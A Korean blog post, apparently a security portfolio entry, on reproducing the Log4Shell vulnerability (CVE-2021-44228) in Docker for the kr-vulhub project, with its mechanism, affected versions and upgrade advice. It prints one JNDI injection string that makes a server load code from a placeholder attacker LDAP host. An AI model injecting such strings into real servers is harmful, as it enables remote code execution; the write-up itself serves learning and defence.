---
title: "CVE-2021-44228 Log4Shell 재현과 kr-vulhub 기여"
date: 2026-07-03
category: bugbounty
tags: [cve, log4j, rce, jndi, docker]
summary: Apache Log4j2 원격 코드 실행 취약점을 Docker로 재현하고 vulhub 한글판에 PoC로 정리했다.
repo: https://github.com/mallangmollangquokka/kr-vulhub/tree/main/Apache-Log4j2/CVE-2021-44228
links:
  - label: "kr-vulhub: Apache-Log4j2/CVE-2021-44228"
    href: https://github.com/mallangmollangquokka/kr-vulhub/tree/main/Apache-Log4j2/CVE-2021-44228
  - label: "NVD: CVE-2021-44228"
    href: https://nvd.nist.gov/vuln/detail/CVE-2021-44228
---

Log4Shell을 Docker로 재현하고, vulhub 한글판인 kr-vulhub에 재현 환경을 정리해 기여했다.

| 항목 | 내용 |
|---|---|
| CVE ID | CVE-2021-44228 |
| 영향 소프트웨어 | Apache Log4j2 2.0-beta9 ~ 2.14.1 |
| 유형 | Remote Code Execution |
| CVSS | 10.0 (Critical) |
| 인증 필요 | 불필요 |

## 원리

Log4j2는 로그 메시지에 `${jndi:...}` 형태의 Lookup 표현식이 있으면 해석해서 실행하는데, 이 기능이 사용자 입력에도 검증 없이 적용된다.

HTTP 헤더, 로그인 폼, 파라미터처럼 서버가 로그로 남기는 곳 어디에든 아래 문자열을 넣으면, 서버가 공격자의 LDAP 서버에 접속해서 받아 온 Java 클래스를 실행한다.

```
${jndi:ldap://공격자서버/페이로드}
```

인증이 필요 없고 로그를 남기는 곳이면 어디든 공격 지점이 될 수 있어서 CVSS 10.0을 받았다.

## 재현 환경

저장소에 정리한 것은 다음과 같다.

- Docker Compose로 띄우는 취약한 Log4j2 애플리케이션
- 악성 클래스를 내려 주는 LDAP 서버
- 공격 요청과 결과 화면

## 대응

Log4j2를 2.17.1 이상으로 올려야 한다. 2.15.0과 2.16.0에서도 후속 우회(CVE-2021-45046 등)가 나왔다.
